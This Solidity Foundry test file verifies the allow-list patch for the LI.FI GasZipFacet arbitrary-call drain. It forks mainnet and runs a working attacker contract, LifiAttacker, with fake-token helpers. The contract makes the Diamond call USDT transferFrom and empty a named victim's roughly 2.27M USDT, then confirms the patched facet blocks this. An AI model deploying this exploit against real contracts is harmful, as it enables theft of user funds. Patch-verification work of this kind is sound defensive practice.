// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the LI.FI GasZipFacet arbitrary-call drain (July 2024).
//
// The fix (patch/fix.diff): GasZipFacet.depositToGasZipERC20() runs the same
// LibAllowList check as SwapperV2._executeSwaps() before LibSwap.swap():
// approveTo (for ERC20 inputs) and callTo must be allow-listed contracts and the
// callData selector an allow-listed function, else it reverts with
// ContractCallNotAllowed(). The patched runtime in patch/runtime/<address>.hex is the
// patched source (patch/src/...) compiled with the on-chain facet's exact compiler
// settings, immutables (gasZipRouter) carried over; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode. The LiFiDiamond delegatecalls the facet, so etching the facet
// address patches the Diamond's depositToGasZipERC20 selector.
//
// Run: _shared/run_poc.sh 2024-07-Lifiprotocol_exp --match-path test/Lifiprotocol_patch.sol -vv

library LibSwapP {
    struct SwapData {
        address callTo;
        address approveTo;
        address sendingAssetId;
        address receivingAssetId;
        uint256 fromAmount;
        bytes callData;
        bool requiresDeposit;
    }
}

interface ILiFiDiamondP {
    function depositToGasZipERC20(
        LibSwapP.SwapData calldata _swapData,
        uint256 _destinationChains,
        address _recipient
    ) external;
}

interface IUSDT {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
}

address constant DIAMOND = 0x1231DEB6f5749EF6cE6943a275A1D3E7486F4EaE;
address constant GASZIP_FACET = 0xf28A352377663cA134bd27B582b1a9A4dad7e534;
address constant GASZIP_ROUTER = 0x9E22ebeC84c7e4C4bD6D4aE7FF6f4D436D6D8390;
address constant USDT = 0xdAC17F958D2ee523a2206206994597C13D831ec7;
address constant VICTIM = 0xABE45eA636df7Ac90Fb7D8d8C74a081b169F92eF;
uint256 constant VICTIM_BALANCE = 2_276_295_880_553; // 2,276,295.880553 USDT

/// The DeFiHackLabs attack from test/Lifiprotocol_exp.sol (ContractTest.attack()),
/// moved into its own contract so it can run against both versions. Money is funded
/// with a few wei so its approve() cover step can forward 1 wei (the fork dump gave
/// the original Money address leftover wei; a fresh address starts at 0).
contract LifiAttacker {
    FakeMoney public money;

    function attack() external payable {
        money = new FakeMoney{value: 4}();
        LibSwapP.SwapData memory swapData = LibSwapP.SwapData({
            callTo: USDT,
            approveTo: address(this),
            sendingAssetId: address(money),
            receivingAssetId: address(money),
            fromAmount: 1,
            callData: abi.encodeWithSelector(bytes4(0x23b872dd), VICTIM, address(this), VICTIM_BALANCE),
            requiresDeposit: true
        });
        ILiFiDiamondP(DIAMOND).depositToGasZipERC20(swapData, 0, address(this));
    }

    fallback() external payable {}
}

/// The PoC's `Money`: balanceOf always 1, allowance always 0, approve forwards 1 wei.
contract FakeMoney {
    constructor() payable {}

    function balanceOf(address) external pure returns (uint256) {
        return 1;
    }

    function allowance(address, address) external pure returns (uint256) {
        return 0;
    }

    function approve(address, uint256) external returns (bool) {
        FakeHelp help = new FakeHelp();
        help.sendto{value: 1}(DIAMOND);
        return true;
    }

    fallback() external payable {}
}

contract FakeHelp {
    function sendto(address who) external payable {
        (bool success,) = who.call{value: msg.value}("");
        require(success, "Error");
        selfdestruct(payable(msg.sender));
    }
}

/// Minimal ERC20 for the honest-user flow.
contract TestToken {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        if (allowance[from][msg.sender] != type(uint256).max) allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

/// A DEX that buys TestToken for ETH at a fixed rate of 1 ETH per 1,000 tokens.
contract TestDex {
    function swapTokensForEth(address token, uint256 amountIn) external returns (uint256 amountOut) {
        TestToken(token).transferFrom(msg.sender, address(this), amountIn);
        amountOut = amountIn / 1000;
        (bool ok,) = msg.sender.call{value: amountOut}("");
        require(ok, "eth send failed");
    }

    receive() external payable {}
}

contract LifiprotocolPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xf28a352377663ca134bd27b582b1a9a4dad7e534.hex";
    // LibAllowList storage namespace (AllowListStorage: allowlist, selectorAllowList, contracts)
    bytes32 constant ALLOW_NAMESPACE = keccak256("com.lifi.library.allow.list");

    event Deposit(address from, uint256 chains, uint256 amount, address to);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 20_318_962);
        vm.label(DIAMOND, "LiFiDiamond");
        vm.label(GASZIP_FACET, "GasZipFacet");
        vm.label(USDT, "USDT");
        vm.label(VICTIM, "Victim");
    }

    function _applyPatch() internal {
        vm.etch(GASZIP_FACET, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (LifiAttacker attacker) {
        // CREATE2: the fork state already has code (0x00) at this test
        // contract's first CREATE address, which makes the original test hit CreateCollision.
        attacker = new LifiAttacker{salt: bytes32(uint256(0x11f1))}();
        vm.deal(address(attacker), 1 ether);
    }

    /// What LI.FI's owner does through DexManagerFacet.addDex / setFunctionApprovalBySignature
    /// (that facet is not in this fork's state): write the allow-list entries directly.
    function _allowContract(address c) internal {
        vm.store(DIAMOND, keccak256(abi.encode(c, ALLOW_NAMESPACE)), bytes32(uint256(1)));
    }

    function _allowSelector(bytes4 s) internal {
        vm.store(DIAMOND, keccak256(abi.encode(s, uint256(ALLOW_NAMESPACE) + 1)), bytes32(uint256(1)));
    }

    /// Control: the unpatched facet lets the attacker drain the approved victim.
    function test_vulnerable_drainsApprovedVictim() public {
        LifiAttacker attacker = _newAttacker();
        assertEq(IUSDT(USDT).balanceOf(VICTIM), VICTIM_BALANCE);
        attacker.attack();
        emit log_named_decimal_uint("vulnerable: attacker USDT", IUSDT(USDT).balanceOf(address(attacker)), 6);
        emit log_named_decimal_uint("vulnerable: victim USDT", IUSDT(USDT).balanceOf(VICTIM), 6);
        assertEq(IUSDT(USDT).balanceOf(address(attacker)), VICTIM_BALANCE, "attacker took the victim's USDT");
        assertEq(IUSDT(USDT).balanceOf(VICTIM), 0, "victim drained");
    }

    /// The patched facet: the same attack reverts before any external call.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        LifiAttacker attacker = _newAttacker();
        vm.expectRevert(bytes4(keccak256("ContractCallNotAllowed()")));
        attacker.attack();
        emit log_named_decimal_uint("patched: attacker USDT", IUSDT(USDT).balanceOf(address(attacker)), 6);
        emit log_named_decimal_uint("patched: victim USDT", IUSDT(USDT).balanceOf(VICTIM), 6);
        assertEq(IUSDT(USDT).balanceOf(address(attacker)), 0, "attacker gets nothing");
        assertEq(IUSDT(USDT).balanceOf(VICTIM), VICTIM_BALANCE, "victim keeps all USDT");
        assertEq(IUSDT(USDT).allowance(VICTIM, DIAMOND), type(uint256).max, "approval untouched");
    }

    /// Allow-listing USDT as a "DEX" is not enough: transferFrom is not an allowed selector.
    function test_patched_unlistedSelectorRejected() public {
        _applyPatch();
        LifiAttacker attacker = _newAttacker();
        _allowContract(USDT);
        _allowContract(address(attacker));
        vm.expectRevert(bytes4(keccak256("ContractCallNotAllowed()")));
        attacker.attack();
        assertEq(IUSDT(USDT).balanceOf(VICTIM), VICTIM_BALANCE, "victim keeps all USDT");
    }

    /// The protocol step still works for an honest route: tokens the Diamond holds are
    /// swapped to ETH on an allow-listed DEX and the ETH is deposited to gas.zip.
    function test_patched_allowListedSwapDepositsToGasZip() public {
        _applyPatch();
        TestToken token = new TestToken{salt: bytes32(uint256(0x11f1))}();
        TestDex dex = new TestDex{salt: bytes32(uint256(0x11f1))}();
        vm.deal(address(dex), 10 ether);
        _allowContract(address(dex));
        _allowSelector(TestDex.swapTokensForEth.selector);

        uint256 amountIn = 2_000 ether; // -> 2 ETH at the dex's rate
        token.mint(DIAMOND, amountIn); // e.g. deposited by an earlier step of the route
        address recipient = makeAddr("recipient");

        LibSwapP.SwapData memory swapData = LibSwapP.SwapData({
            callTo: address(dex),
            approveTo: address(dex),
            sendingAssetId: address(token),
            receivingAssetId: address(0),
            fromAmount: amountIn,
            callData: abi.encodeCall(TestDex.swapTokensForEth, (address(token), amountIn)),
            requiresDeposit: false
        });

        uint256 diamondEthBefore = DIAMOND.balance;
        uint256 routerBefore = GASZIP_ROUTER.balance;
        vm.expectEmit(true, true, true, true, GASZIP_ROUTER);
        emit Deposit(DIAMOND, 42, 2 ether, recipient);
        ILiFiDiamondP(DIAMOND).depositToGasZipERC20(swapData, 42, recipient);

        assertEq(token.balanceOf(DIAMOND), 0, "tokens swapped");
        assertEq(token.balanceOf(address(dex)), amountIn, "dex received the tokens");
        assertEq(GASZIP_ROUTER.balance, routerBefore + 2 ether, "gas.zip received the swap output");
        assertEq(DIAMOND.balance, diamondEthBefore, "no ETH left in the Diamond");
    }
}
